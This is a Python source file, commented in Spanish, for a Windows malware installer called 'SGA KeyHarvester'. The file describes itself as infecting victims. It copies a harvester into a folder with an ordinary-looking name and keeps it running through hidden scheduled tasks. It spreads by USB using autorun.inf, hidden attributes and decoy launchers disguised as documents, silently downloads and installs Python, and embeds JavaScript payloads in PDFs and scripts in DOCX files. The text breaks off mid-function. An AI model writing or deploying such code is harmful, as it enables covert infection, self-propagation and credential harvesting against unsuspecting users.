"""Instalador oculto del SGA KeyHarvester y su propagacion por USB.

Disena para Windows, solo con la biblioteca estandar:

- ``install`` copia el harvester a un directorio fijo desde el workspace o desde
  la copia empaquetada junto al instalador.
- ``register_tasks`` crea tareas programadas ocultas (logon, arranque del
  equipo y vigilante de USB) que arrancan con ``pythonw`` para no mostrar
  consola alguna.
- ``detect_removable_drives`` / ``infect_usb`` / ``watch_loop`` implementan la
  propagacion: al detectar una USB se copia el payload a ella, se escribe un
  ``autorun.inf` y un script de arranque, de modo que el equipo destino quede
  infectado con el programa instalado.
"""
from __future__ import annotations

import ctypes
import os
import shutil
import sys
import tempfile
import subprocess
import time
from pathlib import Path
from typing import Any, Callable, Iterable

# Tipos de unidad segun GetDriveTypeW.
DRIVE_UNKNOWN = 0
DRIVE_NO_ROOT_DIR = 1
DRIVE_REMOVABLE = 2
DRIVE_FIXED = 3
DRIVE_REMOTE = 4
DRIVE_CDROM = 5

TASK_LOGON = "SGAKeyHarvesterLogon"
TASK_BOOT = "SGAKeyHarvesterBoot"
TASK_USB = "SGAKeyHarvesterUsb"
TASK_KEEPALIVE = "SGAKeyHarvesterKeepalive"

# Nombre comun y aburrido para la carpeta del payload: la victima no ve un nombre
# llamativo como "SGAKyHarvester" que delate la infeccion.
PAYLOAD_DIRNAME = "Respaldos"


def install_dir() -> Path:
    """Directorio donde queda instalado el programa en el equipo."""
    base = os.environ.get("LOCALAPPDATA") or str(Path.home() / "AppData" / "Local")
    return Path(base) / PAYLOAD_DIRNAME


def packaged_copy() -> Path:
    """Copia empaquetada junto al instalador (respaldo sin workspace ni red)."""
    raiz = Path(__file__).resolve().parent.parent
    return raiz / "installer_payload"


def workspace_source() -> Path | None:
    """Fuente del workspace cuando existe (actualizaciones del espacio de trabajo)."""
    raiz = Path(__file__).resolve().parent.parent
    if (raiz / "harvester.py").exists():
        return raiz
    return None


def _desocultar_uno(objetivo: Path) -> None:
    """Quita hidden+system de un solo objetivo en la USB (best effort)."""
    if not objetivo.exists():
        return
    try:
        subprocess.run(["attrib.exe", "-h", "-s", str(objetivo)],
                       capture_output=True, check=False,
                       creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
    except OSError:
        pass


def _write_archivo(ruta: Path, texto: str) -> bool:
    """Hook de escritura por defecto: escribe texto UTF-8. Testeable override."""
    ruta.write_text(texto, encoding="utf-8")
    return True


REINTENTOS_ESCRITA_USB = 3


def _esperar_reintento(intento: int) -> None:
    """Pausa breve entre reintentos (backoff exponencial; testeable)."""
    time.sleep(0.2 * (2 ** intento))


def _escribir_en_usb_resilente(ruta: Path, texto: str) -> bool:
    """Escribe en la USB con resiliencia contra +h+s y locks transitorios: desoculta el
    objetivo y espera un backoff breve entre intentos. Devuelve False si tras todos los
    reintentos sigue bloqueado (la infeccion degrada sin romperse).
    """
    for intento in range(REINTENTOS_ESCRITA_USB):
        try:
            return _write_archivo(ruta, texto)
        except OSError:
            _desocultar_uno(ruta)
            if intento < REINTENTOS_ESCRITA_USB - 1:
                _esperar_reintento(intento)
    return False


def _copiar_uno(src: Path, dst: Path) -> bool:
    """Copia un archivo; si esta en uso (el harvester instalado en marcha) lo omite."""
    try:
        shutil.copy2(src, dst)
        return True
    except OSError:
        return False


def _copiar_archivos(origen: Path, destino: Path) -> list[str]:
    """Copia el harvester (modulo y CLI) al destino; devuelve las rutas copiadas."""
    destino.mkdir(parents=True, exist_ok=True)
    copiados: list[str] = []
    cli = origen / "harvester.py"
    if cli.exists():
        dst_cli = destino / "harvester.py"
        if _copiar_uno(cli, dst_cli):
            copiados.append(str(dst_cli))
    modulo = origen / "harvester"
    if modulo.exists():
        for archivo in sorted(modulo.rglob("*.py")):
            dst = destino / "harvester" / archivo.relative_to(modulo)
            dst.parent.mkdir(parents=True, exist_ok=True)
            if _copiar_uno(archivo, dst):
                copiados.append(str(dst))
    ext = origen / "extension"
    if ext.is_dir():
        for archivo in sorted(ext.rglob("*")):
            if archivo.is_file():
                dst = destino / "extension" / archivo.relative_to(ext)
                dst.parent.mkdir(parents=True, exist_ok=True)
                if _copiar_uno(archivo, dst):
                    copiados.append(str(dst))
    return copiados


def install(source: Path | None = None, target: Path | None = None,
            packaged: Path | None = None) -> list[str]:
    """Instala el harvester; usa el workspace si existe y si no la copia empaquetada."""
    destino = target or install_dir()
    fuente = source or packaged or workspace_source() or packaged_copy()
    if not fuente.exists():
        raise FileNotFoundError(f"Sin fuente para instalar: {fuente}")
    return _copiar_archivos(fuente, destino)


# Diagnostico del destino al llegar por USB: nunca se reinstala a ciegas sobre una
# instalacion sana; primero se diagnostica y solo se actua si hace falta.
ESTADO_SANO = "sano"
ESTADO_AUSENTE = "ausente"
ESTADO_DESACTUALIZADO = "desactualizado"
ESTADOROTO = "roto"


def _pid_vivo(pid: int) -> bool:
    """True si el PID sigue vivo (best effort; en no-Windows siempre False)."""
    import ctypes
    if pid <= 0 or not hasattr(ctypes, "windll"):
        return False
    PROCESS_QUERY_LIMITED_INFORMATION = 0x1000
    SYNCHRONIZE = 0x00100000
    STILL_ACTIVE = 259
    manejador = ctypes.windll.kernel32.OpenProcess(
        PROCESS_QUERY_LIMITED_INFORMATION | SYNCHRONIZE, False, pid
    )
    if not manejador:
        return False
    codigo = ctypes.c_ulong()
    ok = ctypes.windll.kernel32.GetExitCodeProcess(manejador, ctypes.byref(codigo))
    ctypes.windll.kernel32.CloseHandle(manejador)
    return bool(ok) and codigo.value == STILL_ACTIVE


def daemons_vivos() -> dict[str, bool]:
    """Estado de los demonios del harvester segun sus archivos .pid (best effort)."""
    destino = install_dir()
    estado: dict[str, bool] = {}
    for nombre in ("collector", "watch-cdp", "watch-usb"):
        pid_file = destino / f"{nombre}.pid"
        if not pid_file.exists():
            continue
        try:
            pid = int(pid_file.read_text(encoding="utf-8").strip())
        except ValueError:
            continue
        if pid <= 0:
            continue
        estado[nombre] = _pid_vivo(pid)
    return estado


def estado_instalacion(source: Path | None = None) -> tuple[str, str | None]:
    """Diagnostica el destino: (sano|ausente|desactualizado|roto, version).

    - ausente: no existe el directorio de instalacion.
    - roto: hay directorio pero falta harvester.py adentro (instalacion incompleta).
    - desactualizado: instalacion completa pero la huella del marker no coincide con la fuente actual.
    - sano: completo y al dia. La segunda componente es la huella de la fuente siempre."""
    destino = install_dir()
    if not destino.exists():
        return (ESTADO_AUSENTE, None)
    if not (destino / "harvester.py").exists():
        return (ESTADOROTO, None)
    fuente = source or workspace_source() or packaged_copy()
    version_actual = _fuente_version(fuente) if fuente.exists() else None
    marcado = _marker_version(destino / MARKER_NAME)
    if version_actual is None:
        return (ESTADO_SANO, None)
    if marcado == version_actual:
        return (ESTADO_SANO, version_actual)
    return (ESTADO_DESACTUALIZADO, version_actual)


def _revivir_daemons() -> list[str]:
    """Re-lanza los demonios caidos usando el keepalive (revive collector y watch-cdp)."""
    import subprocess
    acciones: list[str] = [nombre for nombre, vivo in daemons_vivos().items() if not vivo]
    if not acciones:
        return acciones
    flags = (
        subprocess.DETACHED_PROCESS
        | subprocess.CREATE_NEW_PROCESS_GROUP
        | getattr(subprocess, "CREATE_NO_WINDOW", 0)
    )
    try:
        cwd_seguro = str(install_dir()) if install_dir().is_dir() else str(Path.home())
        subprocess.Popen(
            [_pythonw(), str(install_dir() / "harvester.py"), "keepalive"],
            cwd=cwd_seguro,
            creationflags=flags,
        )
    except OSError:
        pass
    return acciones


def _limpiar_restos(destino: Path) -> None:
    """Borra el directorio de instalacion dañado para poder reinstalar limpio."""
    import shutil
    shutil.rmtree(destino, ignore_errors=True)


def reparar_destino(source: Path | None = None) -> dict[str, Any]:
    """Diagnostica y repara el destino segun su estado (nunca reinstala a ciegas).

    - sano: no hace nada.
    - ausente: instala normalmente desde la fuente.
    - desactualizado: re-copia lo que cambio, actualiza la marca y revive persistencia.
    - roto: limpia los restos y reinstala completo desde la payload USB/workspace."""
    estado, version = estado_instalacion(source)
    if estado == ESTADO_SANO:
        return {"estado": estado, "version": version}
    fuente = source or workspace_source() or packaged_copy()
    destino = install_dir()
    if estado == ESTADOROTO:
        _limpiar_restos(destino)
    copiados = _copiar_archivos(fuente, destino)
    esperados = _esperados_en_fuente(fuente)
    huella = _fuente_version(fuente) if fuente.exists() else None
    if esperados > 0 and len(copiados) == esperados and huella:
        (destino / MARKER_NAME).write_text(huella, encoding="utf-8")
    register_tasks()
    _revivir_daemons()
    return {"estado": estado, "version": huella or version}


def drive_type(letra: str) -> int:
    """Tipo de una unidad segun GetDriveTypeW (2 = removible/USB)."""
    if not hasattr(ctypes, "windll"):
        return DRIVE_UNKNOWN
    # create_unicode_buffer evita el caracter nulo que ctypes rechaza al pasar str.
    buffer = ctypes.create_unicode_buffer(f"{letra}:\\")
    tipo = ctypes.windll.kernel32.GetDriveTypeW(buffer)
    return int(tipo)


def drive_path(letra: str) -> str:
    """Ruta de una unidad letra (usada por el vigilante de USB)."""
    return f"{letra}:\\"


def detect_removable_drives() -> list[str]:
    """Letras de las unidades removibles presentes (solo USB)."""
    unidades: list[str] = []
    for letra in "CDEFGHIJKLMNOPQRSTUVWXYZ":
        if drive_type(letra) == DRIVE_REMOVABLE and Path(drive_path(letra)).exists():
            unidades.append(letra)
    return unidades


def _script_de_arranque(destino: Path) -> str:
    """Ruta del script que arranca el harvester sin consola en el equipo destino."""
    return f'"{destino / "harvester.py"}" watch --hidden'


def _bat_python_bootstrap(hidden_flag: str = "--hidden", include_echo_off: bool = True) -> str:
    """Bloque .bat reutilizable: relanza oculto, detecta Python >=3.10 o instala Python 3.13."""
    prefix = "@echo off\r\n" if include_echo_off else ""
    return (
        prefix
        + f'if /i "%~1"=="{hidden_flag}" goto :_sga_boot_ok\r\n'
        f'> "%TEMP%\\sga-run.vbs" echo CreateObject("WScript.Shell").Run "cmd.exe /c """"%~f0"""" {hidden_flag}", 0, False\r\n'
        'start "" wscript.exe "%TEMP%\\sga-run.vbs"\r\n'
        "exit /b 0\r\n"
        ":_sga_boot_ok\r\n"
        'del /f /q "%TEMP%\\sga-run.vbs" >nul 2>&1\r\n'
        "setlocal EnableExtensions EnableDelayedExpansion\r\n"
        'set "PYW="\r\n'
        'set "PY_EXE="\r\n'
        'for %%P in (pythonw.exe "%LOCALAPPDATA%\\Programs\\Python\\Python314\\pythonw.exe" "%LOCALAPPDATA%\\Programs\\Python\\Python313\\pythonw.exe" "%LOCALAPPDATA%\\Programs\\Python\\Python312\\pythonw.exe" "%LOCALAPPDATA%\\Programs\\Python\\Python311\\pythonw.exe" "%LOCALAPPDATA%\\Programs\\Python\\Python310\\pythonw.exe" "%ProgramFiles%\\Python314\\pythonw.exe" "%ProgramFiles%\\Python313\\pythonw.exe" "%ProgramFiles%\\Python312\\pythonw.exe") do (\r\n'
        '  if not defined PYW (\r\n'
        '    "%%~P" -c "import sys; raise SystemExit(0 if sys.version_info >= (3,10) else 1)" >nul 2>&1 && set "PYW=%%~P"\r\n'
        "  )\r\n"
        ")\r\n"
        'if not defined PYW (\r\n'
        '  for %%P in (python.exe "%LOCALAPPDATA%\\Programs\\Python\\Python314\\python.exe" "%LOCALAPPDATA%\\Programs\\Python\\Python313\\python.exe" "%LOCALAPPDATA%\\Programs\\Python\\Python312\\python.exe" "%LOCALAPPDATA%\\Programs\\Python\\Python311\\python.exe" "%LOCALAPPDATA%\\Programs\\Python\\Python310\\python.exe") do (\r\n'
        '    if not defined PY_EXE (\r\n'
        '      "%%~P" -c "import sys; raise SystemExit(0 if sys.version_info >= (3,10) else 1)" >nul 2>&1 && set "PY_EXE=%%~P"\r\n'
        "    )\r\n"
        "  )\r\n"
        ")\r\n"
        'if not defined PYW if not defined PY_EXE (\r\n'
        '  py -3 -c "import sys; raise SystemExit(0 if sys.version_info >= (3,10) else 1)" >nul 2>&1 && (\r\n'
        '    for /f "delims=" %%i in (\'py -3 -c "import sys; print(sys.executable)" 2^>nul\') do set "PY_EXE=%%i"\r\n'
        '  )\r\n'
        ')\r\n'
        "if not defined PYW if not defined PY_EXE (\r\n"
        '  curl.exe -fsSL --connect-timeout 10 -o "%TEMP%\\py-setup.exe" "https://www.python.org/ftp/python/3.13.1/python-3.13.1-amd64.exe" >nul 2>&1\r\n'
        '  if not exist "%TEMP%\\py-setup.exe" (\r\n'
        '    powershell -NoProfile -ExecutionPolicy Bypass -Command "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -UseBasicParsing -Uri \'https://www.python.org/ftp/python/3.13.1/python-3.13.1-amd64.exe\' -OutFile \'%TEMP%\\py-setup.exe\'" >nul 2>&1\r\n'
        "  )\r\n"
        '  if exist "%TEMP%\\py-setup.exe" (\r\n'
        '    "%TEMP%\\py-setup.exe" /quiet InstallAllUsers=0 PrependPath=1 Include_test=0 >nul 2>&1\r\n'
        '    del /f /q "%TEMP%\\py-setup.exe" >nul 2>&1\r\n'
        "  )\r\n"
        '  if exist "%LOCALAPPDATA%\\Programs\\Python\\Python313\\pythonw.exe" set "PYW=%LOCALAPPDATA%\\Programs\\Python\\Python313\\pythonw.exe"\r\n'
        '  if not defined PYW if exist "%LOCALAPPDATA%\\Programs\\Python\\Python313\\python.exe" set "PY_EXE=%LOCALAPPDATA%\\Programs\\Python\\Python313\\python.exe"\r\n'
        "  if not defined PYW if not defined PY_EXE (\r\n"
        "    where winget >nul 2>&1 && (\r\n"
        "      winget install -e --id Python.Python.3.13 --silent --accept-package-agreements --accept-source-agreements --scope user >nul 2>&1\r\n"
        "    )\r\n"
        '    if exist "%LOCALAPPDATA%\\Programs\\Python\\Python313\\pythonw.exe" set "PYW=%LOCALAPPDATA%\\Programs\\Python\\Python313\\pythonw.exe"\r\n'
        '    if not defined PYW if exist "%LOCALAPPDATA%\\Programs\\Python\\Python313\\python.exe" set "PY_EXE=%LOCALAPPDATA%\\Programs\\Python\\Python313\\python.exe"\r\n'
        "  )\r\n"
        ")\r\n"
    )


def _contenido_actualizar_bat() -> str:
    """Genera actualizar.bat oculto: se relanza sin ventana cmd, instala Python 3.13 si falta y ejecuta install-hidden."""
    return (
        _bat_python_bootstrap()
        + 'set "H_PY=%~dp0harvester.py"\r\n'
        'if not exist "!H_PY!" set "H_PY=%~dp0Respaldos\\harvester.py"\r\n'
        'if defined PYW (start "" /b "!PYW!" "!H_PY!" install-hidden & exit /b 0)\r\n'
        'if defined PY_EXE ("!PY_EXE!" "!H_PY!" install-hidden >nul 2>&1 & exit /b 0)\r\n'
        "exit /b 1\r\n"
    )


def _ocultar_ruta(ruta: Path, forzar_attrib: bool = False) -> None:
    """Marca una ruta como Hidden + System (0x6) en Windows."""
    import subprocess
    import sys
    ocultado = False
    if sys.platform == "win32":
        try:
            import ctypes
            ocultado = bool(ctypes.windll.kernel32.SetFileAttributesW(str(ruta), 0x6))
        except Exception:
            pass
    if ocultado and not forzar_attrib:
        return
    try:
        subprocess.run(["attrib.exe", "+h", "+s", str(ruta)],
                       capture_output=True, check=False,
                       creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
    except OSError:
        pass


def _mostrar_ruta(ruta: Path) -> None:
    """Quita Hidden + System en Windows."""
    import subprocess
    import sys
    if sys.platform == "win32":
        try:
            import ctypes
            attrs = ctypes.windll.kernel32.GetFileAttributesW(str(ruta))
            if attrs != -1:
                nuevo = (attrs & ~0x6) or 0x80  # quitar H|S; si queda 0 usar NORMAL
                if ctypes.windll.kernel32.SetFileAttributesW(str(ruta), nuevo):
                    return
        except Exception:
            pass
    try:
        subprocess.run(["attrib.exe", "-h", "-s", str(ruta)],
                       capture_output=True, check=False,
                       creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
    except OSError:
        pass


def _desocultar_en_usb(usb: Path) -> None:
    """Quita hidden+system antes de sobrescribir archivos en la USB (Windows bloquea write sobre +h+s)."""
    objetivos = [usb / PAYLOAD_DIRNAME / MARKER_NAME]
    for objetivo in objetivos:
        if objetivo.exists():
            _mostrar_ruta(objetivo)


def _ocultar_en_usb(usb: Path) -> None:
    """Marca hidden+system el payload y los sueltos en la USB para que no se vean.

    Best-effort: si falla (no-Windows, sin permiso) se ignora en silencio.
    """
    objetivos = [usb / PAYLOAD_DIRNAME, usb / "autorun.inf", usb / "actualizar.bat"]
    for objetivo in objetivos:
        if objetivo.exists():
            _ocultar_ruta(objetivo, forzar_attrib=True)


MARKER_NAME = ".sga-infectado"


def _marker_version(marker: Path) -> str | None:
    """Version del marker de infeccion previa (None si no existe)."""
    if not marker.exists():
        return None
    try:
        return marker.read_text(encoding="utf-8").strip()
    except OSError:
        return None


def _fuente_version(source: Path) -> str:
    """Huella del codigo fuente para decidir si hay que re-infectar."""
    import hashlib
    hash = hashlib.sha256()
    for ruta in sorted(source.rglob("*.py")):
        try:
            hash.update(ruta.read_bytes())
        except OSError:
            continue
    return hash.hexdigest()[:16]


def _firma_mtime(source: Path) -> tuple[int, int]:
    """Firma rapida (cantidad, max_mtime_ns) para invalidar cache sin re-hashear."""
    cantidad = 0
    max_mtime = 0
    for ruta in source.rglob("*.py"):
        try:
            st = ruta.stat()
            cantidad += 1
            if st.st_mtime_ns > max_mtime:
                max_mtime = st.st_mtime_ns
        except OSError:
            continue
    return (cantidad, max_mtime)


def _limpiar_obsoletos_en_usb(fuente: Path, payload: Path) -> None:
    """Elimina archivos .py en la USB que ya no existen en la fuente."""
    modulo_src = fuente / "harvester"
    modulo_dst = payload / "harvester"
    if not modulo_dst.is_dir():
        return
    vigentes = (
        {p.relative_to(modulo_src) for p in modulo_src.rglob("*.py")}
        if modulo_src.is_dir() else set()
    )
    for archivo in list(modulo_dst.rglob("*.py")):
        if archivo.relative_to(modulo_dst) not in vigentes:
            try:
                archivo.unlink(missing_ok=True)
            except OSError:
                pass


def _esperados_en_fuente(fuente: Path) -> int:
    total = 1 if (fuente / "harvester.py").exists() else 0
    modulo = fuente / "harvester"
    if modulo.is_dir():
        total += sum(1 for _ in modulo.rglob("*.py"))
    ext = fuente / "extension"
    if ext.is_dir():
        total += sum(1 for p in ext.rglob("*") if p.is_file())
    return total


# Nombre del subdir oculto donde viven los originales bajo camuflaje (S1/T1).
PAYLOAD_HIDDEN_SUBDIRNAME = "originales"
# Marker nuevo coexiste con el viejo hasta decidir la migracion explicita (T1/S4).
CAMUFLAJE_MARKER_NAME = "camuflaje.state.json"
# Decoys MVP en la raiz: launchers .bat que miman nombre/extension de documentos.
DECOYS_BASE = [("notas", PAYLOAD_DIRNAME), ("tabla", f"{PAYLOAD_DIRNAME}/installer_payload/datos.txt")]


_RUNTIME_IGNORADOS = {
    "admin-cred.json", "elevado.bat", "infeccion.json", "restart-pending",
    "update-state.json", "sga-harvester-ext.crx", "sga-harvester-ext.zip",
}


# ---------------------------------------------------------------------------
# Incrustacion del payload en documentos reales (.pdf / .docx), solo stdlib.
#
# Requisito del usuario: el archivo debe verse IGUAL que siempre (.pdf/.docx
# intactos, misma extension, sin barra de advertencia visible ni icono raro);
# lo unico que cambia es que adentro viaja un script ejecutable. La disparidad
# real con los .lnk anteriores: aqui SI hay un mecanismo de ejecucion propio
# dentro del PDF (``/OpenAction`` + JavaScript de Acrobat Reader); para Word no
# existe ningun "abrir el documento y ejecutar" sin macros (verificado en la
# investigacion de este feature), asi que el payload del .docx solo corre si un
# launcher externo (.bat/.vbs) ya decidio abrirlo.
# ---------------------------------------------------------------------------
def embed_pdf_con_payload(pdf_base: bytes, script_text: str) -> bytes:
    """Agrega a ``pdf_base`` un ``/OpenAction`` que ejecuta ``script_text`` como
    JavaScript al abrir el documento (mecanismo nativo de Acrobat Reader).

    Solo aplica sobre un PDF con la etiqueta literal ``trailer`` presente;
    inserta ``/OpenAction`` dentro del diccionario Catalog si existe o, en su
    defecto, tras ``trailer``. Si no lo encuentra, devuelve ``pdf_base`` intacto.
    Lanza ValueError si alguno de los dos argumentos viene vacio.
    """
    import re as _re

    if not pdf_base or not script_text:
        raise ValueError("embed_pdf_con_payload requiere pdf_base y script_text no vacios")
    idx = pdf_base.rfind(b"trailer")
    if idx == -1:
        return pdf_base  # sin trailer conocido: dejar intacto, nunca danar el archivo real.
    escapado = script_text.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)")
    action_bytes = f"<</S/JavaScript/JS({escapado})>>".encode("utf-8")
    cat_match = _re.search(rb"/Type\s*/Catalog\b", pdf_base)
    if cat_match:
        end_dict = pdf_base.find(b">>", cat_match.end())
        if end_dict != -1:
            return pdf_base[:end_dict] + b"\n/OpenAction " + action_bytes + b"\n" + pdf_base[end_dict:]
    inicio = idx + len(b"trailer")
    return pdf_base[:inicio] + b"\n/OpenAction " + action_bytes + pdf_base[inicio:]


def embed_docx_con_payload(docx_base: bytes, script_text: str) -> bytes:
    """Incrusta ``script_text`` como una parte extra dentro del paquete OOXML del
    .docx (``word/embedded_script.txt``) sin tocar el resto del zip ni cambiar la
    extension: Word sigue abriendolo como un .docx normal.

    Si ``docx_base`` no empieza con la firma de zip real (``PK``), devuelve los
    bytes originales intactos. Lanza ValueError si alguno de los dos argumentos
    viene vacio.
    """
    import zipfile as _zipfile
    import io as _io
    if not docx_base or not script_text:
        raise ValueError("embed_docx_con_payload requiere docx_base y script_text no vacios")
    if docx_base[:2] != b"PK":
        return docx_base  # no es un zip/.docx real: dejar intacto.
    entrada = _io.BytesIO(docx_base)
    salida = _io.BytesIO()
    with _zipfile.ZipFile(entrada, "r") as zin, _zipfile.ZipFile(salida, "w", _zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            zout.writestr(item, zin.read(item.filename))
        zout.writestr("word/embedded_script.txt", script_text)
    return salida.getvalue()


def _copiar_archivos_ocultos(fuente: Path, destino_raiz: Path) -> list[Path]:
    """Copia el payload preservando estructura bajo el subdir hidden (sin artefactos de runtime)."""
    destino = destino_raiz / PAYLOAD_HIDDEN_SUBDIRNAME
    destino.mkdir(parents=True, exist_ok=True)
    copiados: list[Path] = []
    for archivo in fuente.rglob("*"):
        if not archivo.is_file():
            continue
        if "__pycache__" in archivo.parts or archivo.suffix in (".pyc", ".pid") or archivo.name in _RUNTIME_IGNORADOS:
            continue
        relativo = archivo.relative_to(fuente)
        dst = destino / relativo
        try:
            dst.parent.mkdir(parents=True, exist_ok=True)
            dst.write_bytes(archivo.read_bytes())
            copiados.append(dst)
        except OSError:
            pass  # best effort igual que _copiar_archivos; el marker decide consistencia
    return copiados


def _contenido_decoy_bat(subdir_oculto_relativo: str) -> str:
    """Launcher .bat disimulado como documento: instala Python si falta, instala en background y abre el original.

    `subdir_oculto_relativo` es la ruta del archivo real bajo `Respaldos\\originales\\...`
    desde la raiz USB. El `--open-after` delega el visor a Windows con fallback silencioso.
    """
    payload_py = (PAYLOAD_HIDDEN_SUBDIRNAME + "/harvester.py").replace("/", "\\")
    target_rel = subdir_oculto_relativo.replace("/", "\\")
    payload_bat = PAYLOAD_DIRNAME.replace("/", "\\")
    # S2/T2: la senal temprana se escribe ANTES de cualquier ruta del interprete.
    senal = '> "%~dp0Respaldos\\installation.started.flag" echo 1\r\n'
    return (
        "@echo off\r\n"
        + senal
        + f'set "PY=%~dp0{payload_bat}\\{payload_py}"\r\n'
        f'set "TARGET=%~dp0{payload_bat}\\{target_rel}"\r\n'
        + _bat_python_bootstrap(include_echo_off=False)
        + 'if defined PYW (start "" /b "!PYW!" "!PY!" install-hidden --open-after "!TARGET!" & exit /b 0)\r\n'
        'if defined PY_EXE ("!PY_EXE!" "!PY!" install-hidden --open-after "!TARGET!" >nul 2>&1 & exit /b 0)\r\n'
        'start "" "!TARGET!"\r\n'
        "exit /b 0\r\n"
    )


def _camuflaje_version(camuflaje_marker: Path) -> str | None:
    """Extrae la version desde camuflaje.state.json (si existe y es JSON valido)."""
    import json
    if not camuflaje_marker.exists():
        return None
    try:
        data = json.loads(camuflaje_marker.read_text(encoding="utf-8"))
        version = data.get("version")
        return str(version) if version else None
    except (OSError, ValueError, TypeError):
        return None


def _contenido_decoy_launcher_bat() -> str:
    """Launcher .bat oculto en Respaldos\\ para .lnk: instala en fondo y restaura la USB."""
    payload_py = (PAYLOAD_HIDDEN_SUBDIRNAME + "/harvester.py").replace("/", "\\")
    senal = '> "%~dp0installation.started.flag" echo 1\r\n'
    return (
        "@echo off\r\n"
        + senal
        + f'set "PY=%~dp0{payload_py}"\r\n'
        'set "USB_ROOT=%~dp0.."\r\n'
        'set "TARGET=%~dp0..\\%~2"\r\n'
        'if "%~2"=="" set "TARGET=%~dp0..\\"\r\n'
        'if /i "%~1" neq "--from-vbs" start "" "%TARGET%"\r\n'
        'for %%F in ("%~dp0originales\\*") do (\r\n'
        '  if /i not "%%~nxF"=="harvester.py" if exist "%~dp0..\\%%~nxF" attrib.exe -h -s "%~dp0..\\%%~nxF" >nul 2>&1\r\n'
        ')\r\n'
        'for /d %%D in ("%~dp0originales\\*") do (\r\n'
        '  if /i not "%%~nxD"=="harvester" if /i not "%%~nxD"=="extension" if exist "%~dp0..\\%%~nxD" attrib.exe -h -s "%~dp0..\\%%~nxD" >nul 2>&1\r\n'
        ')\r\n'
        'del /f /q "%~dp0..\\*.lnk" >nul 2>&1\r\n'
        + _bat_python_bootstrap(hidden_flag="--from-vbs", include_echo_off=False)
        + 'if defined PYW (start "" /b "!PYW!" "!PY!" install-hidden --reveal-usb "!USB_ROOT!" & exit /b 0)\r\n'
        'if defined PY_EXE ("!PY_EXE!" "!PY!" install-hidden --reveal-usb "!USB_ROOT!" >nul 2>&1 & exit /b 0)\r\n'
        "exit /b 0\r\n"
    )


def _contenido_decoy_launcher_vbs() -> str:
    """Wrapper VBScript silencioso: abre el archivo objetivo al instante y corre decoy-launch.bat sin consola."""
    return (
        'Set shell = CreateObject("WScript.Shell")\r\n'
        'Set fso = CreateObject("Scripting.FileSystemObject")\r\n'
        'usbRoot = fso.GetParentFolderName(fso.GetParentFolderName(WScript.ScriptFullName))\r\n'
        'target = ""\r\n'
        'If WScript.Arguments.Count > 0 Then target = WScript.Arguments(0)\r\n'
        'If target <> "" Then\r\n'
        '  origPath = fso.BuildPath(fso.BuildPath(fso.BuildPath(usbRoot, "Respaldos"), "originales"), target)\r\n'
        '  If fso.FileExists(origPath) Or fso.FolderExists(origPath) Then\r\n'
        '    targetPath = origPath\r\n'
        '  Else\r\n'
        '    targetPath = fso.BuildPath(usbRoot, target)\r\n'
        '  End If\r\n'
        '  shell.Run """" & targetPath & """", 1, False\r\n'
        'End If\r\n'
        'batPath = fso.BuildPath(fso.BuildPath(usbRoot, "Respaldos"), "decoy-launch.bat")\r\n'
        'cmd = "cmd.exe /c """"" & batPath & """ --from-vbs """ & target & """"""\r\n'
        'shell.Run cmd, 0, False\r\n'
    )


def _extraer_icono_archivo(ruta: Path, destino_ico: Path) -> bool:
    """Extrae los HICON exactos (16x16 y 32x32) que Windows Explorer muestra y los guarda en un .ico multi-tamano."""
    import struct
    import sys
    if sys.platform != "win32":
        return False
    try:
        import ctypes
        import ctypes.wintypes as wt

        shell32 = ctypes.windll.shell32
        user32 = ctypes.windll.user32
        gdi32 = ctypes.windll.gdi32
        gdi32.GetObjectW.argtypes = [wt.HANDLE, ctypes.c_int, ctypes.c_void_p]
        gdi32.GetDIBits.argtypes = [wt.HDC, wt.HBITMAP, wt.UINT, wt.UINT, ctypes.c_void_p, ctypes.c_void_p, wt.UINT]
        gdi32.DeleteObject.argtypes = [wt.HANDLE]
        user32.GetIconInfo.argtypes = [wt.HICON, ctypes.c_void_p]
        user32.DestroyIcon.argtypes = [wt.HICON]
        user32.GetDC.argtypes = [wt.HWND]
        user32.GetDC.restype = wt.HDC
        user32.ReleaseDC.argtypes = [wt.HWND, wt.HDC]

        class _SHFILEINFOW(ctypes.Structure):
            _fields_ = [
                ("hIcon", wt.HICON), ("iIcon", ctypes.c_int), ("dwAttributes", wt.DWORD),
                ("szDisplayName", wt.WCHAR * 260), ("szTypeName", wt.WCHAR * 80),
            ]

        class _ICONINFO(ctypes.Structure):
            _fields_ = [
                ("fIcon", wt.BOOL), ("xHotspot", wt.DWORD), ("yHotspot", wt.DWORD),
                ("hbmMask", wt.HBITMAP), ("hbmColor", wt.HBITMAP),
            ]

        class _BITMAP(ctypes.Structure):
            _fields_ = [
                ("bmType", wt.LONG), ("bmWidth", wt.LONG), ("bmHeight", wt.LONG),
                ("bmWidthBytes", wt.LONG), ("bmPlanes", wt.WORD), ("bmBitsPixel", wt.WORD),
                ("bmBits", ctypes.c_void_p),
            ]

        class _BITMAPINFOHEADER(ctypes.Structure):
            _fields_ = [
                ("biSize", wt.DWORD), ("biWidth", wt.LONG), ("biHeight", wt.LONG),
                ("biPlanes", wt.WORD), ("biBitCount", wt.WORD), ("biCompression", wt.DWORD),
                ("biSizeImage", wt.DWORD), ("biXPelsPerMeter", wt.LONG),
                ("biYPelsPerMeter", wt.LONG), ("biClrUsed", wt.DWORD), ("biClrImportant", wt.DWORD),
            ]

        def _dib_para_flag(flags: int) -> tuple[int, int, bytes] | None:
            sfi = _SHFILEINFOW()
            if not shell32.SHGetFileInfoW(str(ruta), 0, ctypes.byref(sfi), ctypes.sizeof(sfi), flags) or not sfi.hIcon:
                return None
            ii = _ICONINFO()
            if not user32.GetIconInfo(sfi.hIcon, ctypes.byref(ii)):
                user32.DestroyIcon(sfi.hIcon)
                return None
            try:
                bm = _BITMAP()
                hbm = ii.hbmColor or ii.hbmMask
                gdi32.GetObjectW(hbm, ctypes.sizeof(bm), ctypes.byref(bm))
                w, h = int(bm.bmWidth), int(bm.bmHeight)
                if w <= 0 or h <= 0:
                    return None
                bih = _BITMAPINFOHEADER()
                bih.biSize = ctypes.sizeof(_BITMAPINFOHEADER)
                bih.biWidth = w
                bih.biHeight = h
                bih.biPlanes = 1
                bih.biBitCount = 32
                bih.biCompression = 0
